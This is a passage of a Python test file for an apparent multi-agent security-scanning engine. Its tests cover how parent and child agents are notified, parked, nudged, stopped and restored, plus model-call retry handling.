    await coordinator.register("child", "SQL Injection", parent_id="root")
    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session)

    root_waiter = asyncio.create_task(coordinator.wait_for_message("root"))
    await asyncio.sleep(0)
    assert not root_waiter.done()

    await coordinator.set_status("child", status, error="Max turns (500) exceeded")
    await notify_parent_on_terminal(coordinator, "child", status)

    await asyncio.wait_for(root_waiter, timeout=1.0)
    assert coordinator.pending_counts.get("root", 0) > 0
    session.close()


@pytest.mark.asyncio
async def test_agent_finish_without_report_still_wakes_parent(tmp_path: Any) -> None:
    # Regression for #947: a child that completes with report_to_parent=False owes its
    # parent a terminal notice, otherwise the parent waits out its full timeout.
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session)

    root_waiter = asyncio.create_task(coordinator.wait_for_message("root"))
    await asyncio.sleep(0)

    await _call_agent_finish(coordinator, "child", "root", report_to_parent=False)

    await asyncio.wait_for(root_waiter, timeout=1.0)
    assert coordinator.statuses["child"] == "completed"
    assert coordinator.pending_counts.get("root", 0) == 1
    session.close()


@pytest.mark.asyncio
async def test_agent_finish_report_suppresses_the_terminal_notice(tmp_path: Any) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session)

    await _call_agent_finish(coordinator, "child", "root", report_to_parent=True)
    # The exit backstop must not duplicate the report the child already delivered.
    await execution._notify_parent_on_exit(coordinator, "child")

    assert coordinator.pending_counts.get("root", 0) == 1
    session.close()


@pytest.mark.asyncio
async def test_stop_agent_notifies_a_parent_that_is_not_the_stopper(tmp_path: Any) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    await coordinator.register("grandchild", "sqli", parent_id="child")
    session = SQLiteSession("child", tmp_path / "agents.db")
    await coordinator.attach_runtime("child", session=session)

    await _call_stop_agent(coordinator, "root", "grandchild")

    assert coordinator.statuses["grandchild"] == "stopped"
    assert coordinator.pending_counts.get("child", 0) == 1
    # The stopper already knows; only the waiting parent needs telling.
    assert coordinator.pending_counts.get("root", 0) == 0
    session.close()


@pytest.mark.asyncio
async def test_stop_agent_does_not_notify_the_stopping_parent(tmp_path: Any) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session)

    await _call_stop_agent(coordinator, "root", "child")

    assert coordinator.pending_counts.get("root", 0) == 0
    session.close()


@pytest.mark.asyncio
async def test_notify_parent_on_terminal_ignores_non_terminal_status(tmp_path: Any) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session)

    await notify_parent_on_terminal(coordinator, "child", "waiting")

    assert coordinator.pending_counts.get("root", 0) == 0
    session.close()


class _RecordingStream:
    def __init__(self) -> None:
        self.cancelled = False
        self.cancel_mode: str | None = None

    def cancel(self, mode: str = "immediate") -> None:
        self.cancelled = True
        self.cancel_mode = mode


@pytest.mark.asyncio
async def test_terminal_notice_does_not_cancel_parent_stream(tmp_path: Any) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    session = SQLiteSession("root", tmp_path / "agents.db")
    stream = _RecordingStream()
    await coordinator.attach_runtime("root", session=session, interrupt_on_message=True)
    await coordinator.attach_stream("root", stream)

    await notify_parent_on_terminal(coordinator, "child", "crashed")

    assert stream.cancelled is False
    assert coordinator.pending_counts.get("root", 0) > 0
    session.close()


@pytest.mark.asyncio
async def test_send_queues_without_session_and_drains_on_consume(tmp_path: Any) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)

    assert await coordinator.send("root", {"from": "user", "content": "hello"}) is True
    assert coordinator.pending_counts["root"] == 1

    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session)

    count, items = await coordinator.consume_pending("root", include_items=True)
    assert count == 1
    assert items[0]["content"] == "hello"
    stored = await session.get_items()
    last = cast("dict[str, Any]", stored[-1])
    assert last["content"] == "hello"
    session.close()


@pytest.mark.asyncio
async def test_error_parked_agent_only_released_by_user_message(tmp_path: Any) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    session = SQLiteSession("child", tmp_path / "agents.db")
    await coordinator.attach_runtime("child", session=session)
    await coordinator.set_status("child", "crashed", error="boom")

    await coordinator.send("child", {"from": "root", "content": "peer nudge"})
    waiter = asyncio.create_task(coordinator.wait_for_message("child"))
    await asyncio.sleep(0.05)
    assert not waiter.done()

    await coordinator.send("child", {"from": "user", "content": "wake up"})
    assert await asyncio.wait_for(waiter, timeout=1.0) is True

    count, items = await coordinator.consume_pending("child", include_items=True)
    assert count == 2
    assert items[0]["content"].endswith("peer nudge")
    assert items[1]["content"] == "wake up"
    session.close()


@pytest.mark.asyncio
async def test_wait_for_message_timeout_returns_false() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("child", "recon", parent_id="root")

    assert await coordinator.wait_for_message("child", timeout=0.05) is False


@pytest.mark.asyncio
async def test_snapshot_round_trip_preserves_mailboxes() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.send("root", {"from": "user", "content": "queued"})

    snap = await coordinator.snapshot()
    restored = AgentCoordinator()
    await restored.restore(snap)

    assert restored.pending_counts["root"] == 1
    assert restored.runtimes["root"].mailbox == [{"from": "user", "content": "queued"}]


@pytest.mark.asyncio
async def test_run_cycle_parked_parks_instead_of_raising(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    async def _boom(*_args: Any, **_kwargs: Any) -> Any:
        raise RuntimeError("unexpected explosion")

    monkeypatch.setattr(execution, "_run_cycle", _boom)

    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)

    result = await execution._run_cycle_parked(
        object(),
        coordinator,
        "root",
        input_data=[],
        run_config=None,  # type: ignore[arg-type]
        context={},
        max_turns=5,
        session=None,
        event_sink=None,
        hooks=None,
    )

    assert result is None
    assert coordinator.statuses["root"] == "failed"
    assert coordinator.errors["root"] == "unexpected explosion"


class _SalvageStream:
    def __init__(self, replay: list[dict[str, Any]]) -> None:
        self._replay = replay

    def to_input_list(self) -> list[dict[str, Any]]:
        return self._replay


@pytest.mark.asyncio
async def test_salvage_stream_to_session_preserves_full_history(tmp_path: Any) -> None:
    session = SQLiteSession("child", tmp_path / "agents.db")
    await session.add_items([{"role": "user", "content": "identity + task"}])
    pre_run = list(await session.get_items())

    # A crash mid-run: the stream produced two turns the SDK never committed.
    stream = _SalvageStream(
        [
            {"role": "assistant", "content": "recon turn 1"},
            {"role": "assistant", "content": "recon turn 2"},
        ]
    )
    await execution._salvage_stream_to_session(session, pre_run, stream, "child")

    stored = [cast("dict[str, Any]", i) for i in await session.get_items()]
    assert [i["content"] for i in stored] == [
        "identity + task",
        "recon turn 1",
        "recon turn 2",
    ]

    # A crash with nothing new to salvage leaves the session untouched.
    await execution._salvage_stream_to_session(
        session, list(await session.get_items()), _SalvageStream([]), "child"
    )
    assert len(await session.get_items()) == 3
    session.close()


@pytest.mark.asyncio
async def test_seed_initial_input_persists_and_is_idempotent(tmp_path: Any) -> None:
    session = SQLiteSession("child", tmp_path / "agents.db")
    identity = [{"role": "user", "content": "You are agent recon (abc); do X."}]

    assert await seed_initial_input(session, identity) is True
    assert len(await session.get_items()) == 1

    # A populated session is left untouched (no duplicate identity message).
    assert await seed_initial_input(session, identity) is False
    assert len(await session.get_items()) == 1

    assert await seed_initial_input(session, []) is False
    session.close()


@pytest.mark.asyncio
async def test_structured_provider_refusal_fails_interactive_agent(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    refusal = "This request was blocked under the provider's usage policy."
    stream = _StructuredRefusalStream(refusal)
    monkeypatch.setattr(
        "security_analyzer.agent_engine.core.execution.Runner.run_streamed", lambda *_args, **_kwargs: stream
    )
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)

    result = await execution._run_cycle(
        MagicMock(),
        coordinator,
        "root",
        input_data="task",
        run_config=MagicMock(),
        context={},
        max_turns=5,
        session=None,
        interactive=True,
        event_sink=None,
        hooks=None,
    )

    assert result is None
    assert coordinator.statuses["root"] == "failed"
    assert coordinator.errors["root"] == refusal


@pytest.mark.asyncio
async def test_structured_provider_refusal_fails_noninteractive_child(
    tmp_path: Any,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    refusal = "This request was blocked under the provider's usage policy."
    stream = _StructuredRefusalStream(refusal)
    monkeypatch.setattr(
        "security_analyzer.agent_engine.core.execution.Runner.run_streamed", lambda *_args, **_kwargs: stream
    )
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session)

    result = await execution._run_cycle(
        MagicMock(),
        coordinator,
        "child",
        input_data="task",
        run_config=MagicMock(),
        context={"parent_id": "root"},
        max_turns=5,
        session=None,
        interactive=False,
        event_sink=None,
        hooks=None,
    )

    assert result is None
    assert coordinator.statuses["child"] == "failed"
    assert coordinator.errors["child"] == refusal
    assert coordinator.pending_counts.get("root", 0) > 0
    session.close()


@pytest.mark.asyncio
async def test_crashing_noninteractive_child_settles_and_wakes_its_parent(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # The exception ends the child's task, so its status and the parent's wake-up
    # have to be settled on the way out or the parent waits on a dead child.
    def _boom(*_args: Any, **_kwargs: Any) -> Any:
        raise RuntimeError("sandbox died mid-turn")

    monkeypatch.setattr("security_analyzer.agent_engine.core.execution.Runner.run_streamed", _boom)
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")

    with pytest.raises(RuntimeError, match="sandbox died mid-turn"):
        await execution._run_cycle(
            MagicMock(),
            coordinator,
            "child",
            input_data="task",
            run_config=MagicMock(),
            context={"parent_id": "root"},
            max_turns=5,
            session=None,
            interactive=False,
            event_sink=None,
            hooks=None,
        )

    assert coordinator.statuses["child"] == "crashed"
    assert coordinator.pending_counts.get("root", 0) > 0


@pytest.mark.asyncio
async def test_run_agent_loop_seeds_identity_before_first_cycle(
    tmp_path: Any, monkeypatch: pytest.MonkeyPatch
) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("child", "recon", parent_id="root")
    session = SQLiteSession("child", tmp_path / "agents.db")

    captured: dict[str, Any] = {}

    async def _crash_first_turn(*_args: Any, **kwargs: Any) -> Any:
        captured["input_data"] = kwargs.get("input_data")
        captured["items_at_start"] = await session.get_items()
        raise RuntimeError("first-turn crash")

    monkeypatch.setattr(execution, "_run_cycle", _crash_first_turn)

    identity = [{"role": "user", "content": "You are agent recon (abc); maintain your identity."}]
    with pytest.raises(RuntimeError, match="first-turn crash"):
        await execution.run_agent_loop(
            agent=object(),
            initial_input=identity,
            run_config=None,  # type: ignore[arg-type]
            context={"agent_id": "child", "parent_id": "root"},
            max_turns=5,
            coordinator=coordinator,
            agent_id="child",
            interactive=False,
            session=session,
        )

    # The first cycle ran with an empty input against the pre-seeded session.
    assert captured["input_data"] == []
    assert captured["items_at_start"]
    # The identity/task survives the first-turn crash, so a revival can resume it.
    stored = await session.get_items()
    assert any("recon" in str(cast("dict[str, Any]", i).get("content", "")) for i in stored)
    session.close()


def _scripted_cycle(
    coordinator: AgentCoordinator,
    agent_id: str,
    statuses: list[str],
    calls: list[Any],
) -> Any:
    """Fake run cycle that leaves ``agent_id`` in a scripted status per call."""

    async def _cycle(*_args: Any, **kwargs: Any) -> Any:
        calls.append(kwargs.get("input_data"))
        status = statuses[min(len(calls) - 1, len(statuses) - 1)]
        await coordinator.set_status(agent_id, status)
        return MagicMock(final_output="plain text, no tool call")

    return _cycle


async def _drive(
    coordinator: AgentCoordinator,
    agent_id: str,
    *,
    interactive: bool,
    max_turns: int = 5,
) -> Any:
    return await execution._run_until_lifecycle(
        MagicMock(),
        coordinator,
        agent_id,
        initial_input=[],
        run_config=MagicMock(),
        context={"agent_id": agent_id, "parent_id": None},
        max_turns=max_turns,
        session=None,
        interactive=interactive,
        event_sink=None,
        hooks=None,
    )


@pytest.mark.asyncio
async def test_interactive_text_only_turn_is_nudged_instead_of_parking(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A no-tool-call turn must not silently hand control back to the user."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _scripted_cycle(coordinator, "root", ["running", "completed"], calls),
    )

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == 2
    # The retry carries an explicit "call a tool" nudge rather than empty input.
    nudge = calls[1][0]["content"]
    assert "without a tool call" in nudge
    assert "wait_for_user" in nudge
    assert coordinator.statuses["root"] == "completed"


@pytest.mark.asyncio
async def test_interactive_explicit_park_gets_no_nudge(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """``waiting`` is only reachable via wait_for_user / wait_for_agents."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _scripted_cycle(coordinator, "root", ["waiting"], calls),
    )

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == 1
    assert coordinator.statuses["root"] == "waiting"


@pytest.mark.asyncio
async def test_interactive_recovery_exhaustion_parks_instead_of_crashing(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A human can resume an interactive scan, so exhaustion parks rather than dies."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _scripted_cycle(coordinator, "root", ["running"], calls),
    )

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == execution._INTERACTIVE_TOOL_RECOVERY_LIMIT
    assert coordinator.statuses["root"] == "waiting"


@pytest.mark.asyncio
async def test_interactive_subagent_exhaustion_tells_its_parent(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A parked child must report up so its parent stops waiting on it.

    The parent is an agent, not a watching human, so a parent blocked in
    wait_for_agents otherwise burns its whole timeout on a completion
    report the child can no longer send.
    """
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _scripted_cycle(coordinator, "child", ["running"], calls),
    )

    await _drive(coordinator, "child", interactive=True)

    assert coordinator.statuses["child"] == "waiting"
    pending, items = await coordinator.consume_pending("root", include_items=True)
    assert pending == 1
    notice = str(items[0])
    assert "child" in notice
    assert "parked" in notice


@pytest.mark.asyncio
async def test_interactive_root_exhaustion_notifies_nobody(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The root has no parent to report to, so parking stays silent."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _scripted_cycle(coordinator, "root", ["running"], []),
    )

    await _drive(coordinator, "root", interactive=True)

    pending, _ = await coordinator.consume_pending("root")
    assert pending == 0


@pytest.mark.asyncio
async def test_noninteractive_recovery_exhaustion_crashes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """No user is present to resume an autonomous run, so it still fails loudly."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle",
        _scripted_cycle(coordinator, "root", ["running"], calls),
    )

    with pytest.raises(MaxTurnsExceeded):
        await _drive(coordinator, "root", interactive=False, max_turns=2)

    assert len(calls) == 2
    assert coordinator.statuses["root"] == "crashed"


@pytest.mark.asyncio
async def test_tool_required_message_is_persisted_to_the_session(tmp_path: Any) -> None:
    session = SQLiteSession("root", tmp_path / "agents.db")

    assert (
        await execution._append_tool_required_message(
            session=session,
            context={"parent_id": None},
            attempt=1,
            limit=3,
            interactive=True,
        )
        == []
    )

    stored = [cast("dict[str, Any]", i) for i in await session.get_items()]
    assert "finish_scan" in stored[0]["content"]
    assert "wait_for_user" in stored[0]["content"]
    session.close()


@pytest.mark.asyncio
async def test_recovery_count_survives_a_snapshot_round_trip(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A resumed agent must not earn a fresh nudge budget and loop forever."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _scripted_cycle(coordinator, "root", ["running"], calls),
    )

    await _drive(coordinator, "root", interactive=True)
    assert coordinator.recovery_counts["root"] == execution._INTERACTIVE_TOOL_RECOVERY_LIMIT

    restored = AgentCoordinator()
    await restored.restore(await coordinator.snapshot())
    assert restored.recovery_counts["root"] == execution._INTERACTIVE_TOOL_RECOVERY_LIMIT

    # The restored agent is already at its cap, so it parks after a single
    # further text-only cycle instead of starting the whole budget over.
    resumed_calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _scripted_cycle(restored, "root", ["running"], resumed_calls),
    )
    await _drive(restored, "root", interactive=True)

    assert len(resumed_calls) == 1
    assert restored.statuses["root"] == "waiting"


@pytest.mark.asyncio
async def test_recovery_count_is_cleared_by_a_lifecycle_tool(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _scripted_cycle(coordinator, "root", ["running", "completed"], calls),
    )

    await _drive(coordinator, "root", interactive=True)

    assert "root" not in coordinator.recovery_counts


@pytest.mark.asyncio
async def test_agent_awaiting_a_human_is_never_auto_resumed() -> None:
    """The user can message any agent, so parking for one is not root-only."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")

    for agent_id in ("root", "child"):
        await coordinator.park_waiting(agent_id, wait_kind="user")
        assert await execution._plain_waiting_timeout(coordinator, agent_id) is None


@pytest.mark.asyncio
async def test_agent_awaiting_other_agents_is_re_checked_on_a_timer() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.park_waiting("root", wait_kind="agents")

    timeout = await execution._plain_waiting_timeout(coordinator, "root")
    assert timeout == execution._WAITING_AUTO_RESUME_TIMEOUT_S


@pytest.mark.asyncio
async def test_idle_auto_resumes_stop_after_their_budget() -> None:
    """A wedged agent must not burn a model turn per timeout for the whole scan."""
    coordinator = AgentCoordinator()
    await coordinator.register("child", "recon", parent_id="root")
    await coordinator.park_waiting("child", wait_kind="agents")

    for _ in range(execution._MAX_IDLE_AUTO_RESUMES):
        assert await execution._plain_waiting_timeout(coordinator, "child") is not None
        await coordinator.record_idle_resume("child")

    assert await execution._plain_waiting_timeout(coordinator, "child") is None

    # A real message is real progress, so the budget starts over.
    await coordinator.reset_idle_resumes("child")
    assert await execution._plain_waiting_timeout(coordinator, "child") is not None


@pytest.mark.asyncio
async def test_wait_kind_survives_a_snapshot_round_trip() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.park_waiting("root", wait_kind="user")
    await coordinator.record_idle_resume("root")

    restored = AgentCoordinator()
    await restored.restore(await coordinator.snapshot())

    assert restored.wait_kinds["root"] == "user"
    assert restored.idle_resume_counts["root"] == 1
    assert await execution._plain_waiting_timeout(restored, "root") is None


@pytest.mark.asyncio
async def test_interactive_nudge_offers_waiting_without_repeating() -> None:
    """The nudge is the instruction an agent reads when it is stranded here.

    An agent that ended a turn on plain text reasons off this text, and without
    the clause it restates its answer to reach a tool call, so the user reads it
    twice.
    """
    items = await execution._append_tool_required_message(
        session=None,
        context={"parent_id": None},
        attempt=1,
        limit=3,
        interactive=True,
    )

    assert "call wait_for_user" in items[0]["content"]
    assert "do not repeat it" in items[0]["content"]


@pytest.mark.asyncio
async def test_nudge_names_the_root_finish_tool() -> None:
    coordinator = AgentCoordinator()
    coordinator.root_finish_tool = "finish_pr_review"
    items = await execution._append_tool_required_message(
        session=None,
        context={"parent_id": None, "coordinator": coordinator},
        attempt=1,
        limit=3,
        interactive=False,
    )

    assert "call finish_pr_review" in items[0]["content"]
    assert "finish_scan" not in items[0]["content"]


def _cycle_with_items(
    coordinator: AgentCoordinator,
    agent_id: str,
    script: list[tuple[str, WaitKind | None, list[Any]]],
    calls: list[Any],
) -> Any:
    """Fake run cycle scripted as (status, wait_kind, new_items) per call."""

    async def _cycle(*_args: Any, **kwargs: Any) -> Any:
        calls.append(kwargs.get("input_data"))
        status, wait_kind, new_items = script[min(len(calls) - 1, len(script) - 1)]
        if wait_kind is not None:
            await coordinator.park_waiting(agent_id, wait_kind=wait_kind)
        else:
            await coordinator.set_status(agent_id, status)
        return MagicMock(final_output="", new_items=new_items)

    return _cycle


def _text_item(text: str) -> MessageOutputItem:
    return MessageOutputItem(
        agent=MagicMock(),
        raw_item=ResponseOutputMessage(
            id="msg-1",
            content=[ResponseOutputText(type="output_text", text=text, annotations=[])],
            role="assistant",
            status="completed",
            type="message",
        ),
    )


@pytest.mark.asyncio
async def test_silent_wait_for_user_is_sent_back_to_reply(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """``wait_for_user`` carries no text, so a park with nothing said is a silent turn.

    The driver undoes the park and nudges the agent to write its reply; the
    second cycle, which does say something, parks for real.
    """
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _cycle_with_items(
            coordinator,
            "root",
            [("waiting", "user", []), ("waiting", "user", [_text_item("Here is the answer.")])],
            calls,
        ),
    )

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == 2
    nudge = calls[1][0]["content"]
    assert "without having written anything" in nudge
    assert "wait_for_user" in nudge
    assert coordinator.statuses["root"] == "waiting"
    assert coordinator.wait_kinds["root"] == "user"


@pytest.mark.asyncio
async def test_wait_for_user_after_text_parks_without_a_nudge(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Text written in the same turn as the call is the reply; the park stands."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _cycle_with_items(
            coordinator, "root", [("waiting", "user", [_text_item("Done, see above.")])], calls
        ),
    )

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == 1
    assert coordinator.statuses["root"] == "waiting"


@pytest.mark.asyncio
async def test_text_from_an_earlier_nudged_turn_counts_as_the_reply(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A text-only turn is nudged; the bare ``wait_for_user`` that follows is right.

    The words already reached the user in the first cycle, so the second must
    not be bounced back for repeating them.
    """
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _cycle_with_items(
            coordinator,
            "root",
            [
                ("running", None, [_text_item("The scan found two issues.")]),
                ("waiting", "user", []),
            ],
            calls,
        ),
    )

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == 2
    assert coordinator.statuses["root"] == "waiting"


@pytest.mark.asyncio
async def test_whitespace_only_text_does_not_count_as_a_reply(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _cycle_with_items(
            coordinator,
            "root",
            [("waiting", "user", [_text_item(" \n")]), ("waiting", "user", [_text_item("ok")])],
            calls,
        ),
    )

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == 2


@pytest.mark.asyncio
async def test_a_stop_during_a_silent_yield_is_kept(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """An operator stop that lands while the agent is parked must survive the bounce."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []

    async def _park_then_get_stopped(*_args: Any, **kwargs: Any) -> Any:
        calls.append(kwargs.get("input_data"))
        await coordinator.park_waiting("root", wait_kind="user")
        await coordinator.request_stop("root")
        return MagicMock(final_output="", new_items=[])

    monkeypatch.setattr(execution, "_run_cycle_parked", _park_then_get_stopped)

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == 1
    assert coordinator.statuses["root"] == "stopped"


@pytest.mark.asyncio
async def test_resume_silent_user_wait_only_touches_a_user_park() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)

    await coordinator.park_waiting("root", wait_kind="user")
    assert await coordinator.resume_silent_user_wait("root") is True
    assert coordinator.statuses["root"] == "running"
    assert "root" not in coordinator.wait_kinds

    await coordinator.park_waiting("root", wait_kind="agents")
    assert await coordinator.resume_silent_user_wait("root") is False
    assert coordinator.statuses.get("root") == "waiting"

    await coordinator.request_stop("root")
    assert await coordinator.resume_silent_user_wait("root") is False
    assert coordinator.statuses.get("root") == "stopped"


@pytest.mark.asyncio
async def test_a_wait_on_agents_is_never_a_silent_yield(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Only the human wait needs words first; waiting on a child says nothing by design."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _cycle_with_items(coordinator, "root", [("waiting", "agents", [])], calls),
    )

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == 1
    assert coordinator.statuses["root"] == "waiting"


@pytest.mark.asyncio
async def test_repeated_silent_yields_exhaust_the_recovery_budget(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """An agent that never writes anything is parked as stalled, not looped forever."""
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    calls: list[Any] = []
    monkeypatch.setattr(
        execution,
        "_run_cycle_parked",
        _cycle_with_items(coordinator, "root", [("waiting", "user", [])], calls),
    )

    await _drive(coordinator, "root", interactive=True)

    assert len(calls) == execution._INTERACTIVE_TOOL_RECOVERY_LIMIT
    assert coordinator.statuses["root"] == "waiting"
    assert coordinator.wait_kinds["root"] == "stalled"


@pytest.mark.asyncio
async def test_autonomous_nudge_does_not_offer_the_user() -> None:
    """There is nobody attached to an autonomous run to wait for."""
    items = await execution._append_tool_required_message(
        session=None,
        context={"parent_id": None},
        attempt=1,
        limit=3,
        interactive=False,
    )

    assert "wait_for_user" not in items[0]["content"]


@pytest.mark.asyncio
async def test_text_only_filter_scrubs_images_then_chains_existing_filter() -> None:
    run_config = RunConfig(model="m")
    assert execution._with_image_scrub(run_config, {"supports_images": True}) is run_config

    seen: list[ModelInputData] = []

    def _inner(data: CallModelData[Any]) -> ModelInputData:
        seen.append(data.model_data)
        return data.model_data

    run_config = RunConfig(model="m", call_model_input_filter=_inner)
    scrub: Any = execution._with_image_scrub(run_config, {"supports_images": False})
    image = {"type": "input_image", "image_url": "data:image/png;base64,aGk="}
    output = {"type": "function_call_output", "call_id": "c1", "output": [image]}
    data = CallModelData(
        model_data=ModelInputData(input=[cast("Any", output)], instructions="sys"),
        agent=MagicMock(),
        context=None,
    )

    result = await scrub.call_model_input_filter(data)
    assert result is seen[0]
    assert result.input[0]["output"] == [
        {"type": "input_text", "text": execution._TEXT_ONLY_IMAGE_TEXT}
    ]
    assert data.model_data.input[0]["output"] == [image]


# ============================================================================
# merged from test_model_retry__models.py
# ============================================================================
# ============================================================================
# merged from test_model_retry.py
# ============================================================================
"""Tests for the model retry policy used by every agent model call.

The SDK's built-in ``http_status`` policy only retries errors that carry a known
HTTP status code. Quota/billing (and other provider-side) failures often surface
*inside* a streamed response as a bare error with no status code, so RIFTAVYR adds a
statusless retry policy to ``DEFAULT_MODEL_RETRY`` to keep them recoverable — the
behavior the pre-SDK engine had.
"""



from agents.retry import ModelRetryNormalizedError, RetryPolicyContext  # noqa: E402
from security_analyzer.agent_engine.config import codex  # noqa: E402
from security_analyzer.agent_engine.config.models import DEFAULT_MODEL_RETRY, _retry_statusless_provider_errors  # noqa: E402


def _context(
    normalized: ModelRetryNormalizedError, error: Exception | None = None
) -> RetryPolicyContext:
    return RetryPolicyContext(
        error=error or RuntimeError("boom"),
        attempt=1,
        max_retries=5,
        stream=True,
        normalized=normalized,
        provider_advice=None,
    )


def _retries(normalized: ModelRetryNormalizedError, error: Exception | None = None) -> bool:
    """Evaluate the composed DEFAULT_MODEL_RETRY policy for a normalized error."""
    policy = DEFAULT_MODEL_RETRY.policy
    assert policy is not None
    decision = asyncio.run(policy(_context(normalized, error)))
    return bool(getattr(decision, "retry", decision))


@pytest.mark.parametrize("managed", [True, False])
def test_statusless_error_is_retried(monkeypatch, managed) -> None:
